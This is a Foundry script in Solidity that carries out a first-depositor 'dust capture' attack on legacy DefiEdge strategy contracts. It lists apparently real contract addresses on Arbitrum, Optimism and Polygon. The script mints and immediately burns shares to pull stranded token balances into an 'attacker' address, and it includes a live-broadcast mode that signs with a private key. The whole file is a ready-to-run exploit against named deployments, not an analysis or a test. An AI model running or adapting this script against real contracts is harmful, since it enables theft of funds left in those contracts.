// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Script.sol";
import "forge-std/console2.sol";
import "forge-std/StdCheats.sol";

interface IERC20_D {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function decimals() external view returns (uint8);
}

/// @title EX-277 DefiEdge legacy first-depositor dust capture script (Arbitrum / Optimism / Polygon)
/// @notice Dry-run: forge script script/DustCapture.s.sol:DustCapture --rpc-url $RPC_URL --fork-block-number $PIN
///         Broadcast: CONFIRM_BROADCAST=YES PRIVATE_KEY=... ./run.sh --broadcast <chain>
contract DustCapture is Script, StdCheats {
    struct Target { address strat; address t0; address t1; }

    function _targets(uint256 chainid) internal pure returns (Target[] memory t) {
        if (chainid == 42161) {
            t = new Target[](7);
            t[0] = Target(0x96daee2755cB2C22AB512c86235BdBaC65b68f50, 0xDA10009cBd5D07dd0CeCc66161FC93D7c9000da1, 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);
            t[1] = Target(0x12a49F8D6C2E0Db118e3d008a2c30267df820E85, 0xDA10009cBd5D07dd0CeCc66161FC93D7c9000da1, 0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9);
            t[2] = Target(0xa41aB045b4532a2509F35FB1Ac56Dac713A11915, 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1, 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);
            t[3] = Target(0xbAbBe79fe3b788df917D1393c799eAB9303eEb3b, 0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f, 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1);
            t[4] = Target(0xa041d84BfF81E74f8a0201a86dA2F515B66FC22B, 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1, 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);
            t[5] = Target(0xfF3c220d9F487A850422375243Fce007860F6dB2, 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1, 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);
            t[6] = Target(0x871BE605412eC23C5bAeF983eCb38325Ab65F6f9, 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1, 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);
        } else if (chainid == 10) {
            t = new Target[](1);
            t[0] = Target(0x4F2c58d6d93D480887Dc4307e883Dd64FCdEa395, 0x7F5c764cBc14f9669B88837ca1490cCa17c31607, 0xDA10009cBd5D07dd0CeCc66161FC93D7c9000da1);
        } else if (chainid == 137) {
            t = new Target[](1);
            t[0] = Target(0x3FCA3c87C7F6D3Ef209dC4D0b9217dAf76AF5F83, 0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174, 0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619);
        } else {
            revert("EX277: unsupported chain id (use 42161, 10, or 137)");
        }
    }

    function run() external {
        uint256 chainid = block.chainid;
        Target[] memory targets = _targets(chainid);
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address attacker = pk != 0 ? vm.addr(pk) : address(0xBEEF);
        bool dry = (pk == 0);
        if (dry) vm.deal(attacker, 1 ether);

        // preflight: every target must have totalSupply == 0 and nonzero stranded idle AUM
        for (uint256 i = 0; i < targets.length; i++) {
            Target memory t = targets[i];
            (bool okTs, bytes memory tsb) = t.strat.staticcall(abi.encodeWithSelector(bytes4(0x18160ddd)));
            require(okTs, "EX277: totalSupply call failed");
            require(abi.decode(tsb, (uint256)) == 0, "EX277: totalSupply != 0 (already captured)");
            require(IERC20_D(t.t0).balanceOf(t.strat) > 0 || IERC20_D(t.t1).balanceOf(t.strat) > 0, "EX277: no stranded AUM");
            uint8 d0 = IERC20_D(t.t0).decimals();
            uint8 d1 = IERC20_D(t.t1).decimals();
            uint256 dep0 = (10 ** uint256(d0)) / 10000; if (dep0 == 0) dep0 = 1;
            uint256 dep1 = (10 ** uint256(d1)) / 10000; if (dep1 == 0) dep1 = 1;
            if (dry) {
                deal(t.t0, attacker, dep0);
                deal(t.t1, attacker, dep1);
            } else {
                require(IERC20_D(t.t0).balanceOf(attacker) >= dep0, "EX277: insufficient token0 seed");
                require(IERC20_D(t.t1).balanceOf(attacker) >= dep1, "EX277: insufficient token1 seed");
            }
        }
        console2.log("EX277 preflight chainId", chainid);
        console2.log("EX277 targets", targets.length);

        if (pk != 0) vm.startBroadcast(pk);
        else vm.startPrank(attacker);

        for (uint256 i = 0; i < targets.length; i++) {
            Target memory t = targets[i];
            uint256 dep0 = (10 ** uint256(IERC20_D(t.t0).decimals())) / 10000;
            uint256 dep1 = (10 ** uint256(IERC20_D(t.t1).decimals())) / 10000;
            if (dep0 == 0) dep0 = 1;
            if (dep1 == 0) dep1 = 1;

            IERC20_D(t.t0).approve(t.strat, type(uint256).max);
            IERC20_D(t.t1).approve(t.strat, type(uint256).max);
            (bool okMint, bytes memory mret) = t.strat.call(
                abi.encodeWithSelector(bytes4(0xae3dfa28), dep0, dep1, uint256(0), uint256(0), uint256(0))
            );
            if (!okMint) revert(string(abi.encodePacked("EX277: mint failed idx ", _str(i), " ", _reason(mret))));
            (bool okBal, bytes memory bret) = t.strat.staticcall(abi.encodeWithSelector(bytes4(0x70a08231), attacker));
            require(okBal, "EX277: share balance call failed");
            uint256 shares = abi.decode(bret, (uint256));
            require(shares > 0, "EX277: zero shares minted");
            (bool okBurn, bytes memory bret2) = t.strat.call(
                abi.encodeWithSelector(bytes4(0x05a10028), shares, uint256(0), uint256(0))
            );
            if (!okBurn) revert(string(abi.encodePacked("EX277: burn failed idx ", _str(i), " ", _reason(bret2))));
            console2.log("EX277 captured idx", i, "shares", shares);
        }
        if (pk != 0) vm.stopBroadcast(); else vm.stopPrank();

        console2.log("EX277 final token0 balance", IERC20_D(targets[0].t0).balanceOf(attacker));
        console2.log("EX277 final token1 balance", IERC20_D(targets[0].t1).balanceOf(attacker));
    }

    function _str(uint256 v) internal pure returns (string memory) {
        if (v == 0) return "0";
        uint256 n = v; uint256 len;
        while (n != 0) { len++; n /= 10; }
        bytes memory b = new bytes(len);
        while (v != 0) { len--; b[len] = bytes1(uint8(48 + v % 10)); v /= 10; }
        return string(b);
    }
    function _reason(bytes memory ret) internal pure returns (string memory) {
        if (ret.length < 68) return "revert";
        bytes memory slice = new bytes(ret.length - 4);
        for (uint256 i = 4; i < ret.length; i++) slice[i - 4] = ret[i];
        return abi.decode(slice, (string));
    }
}
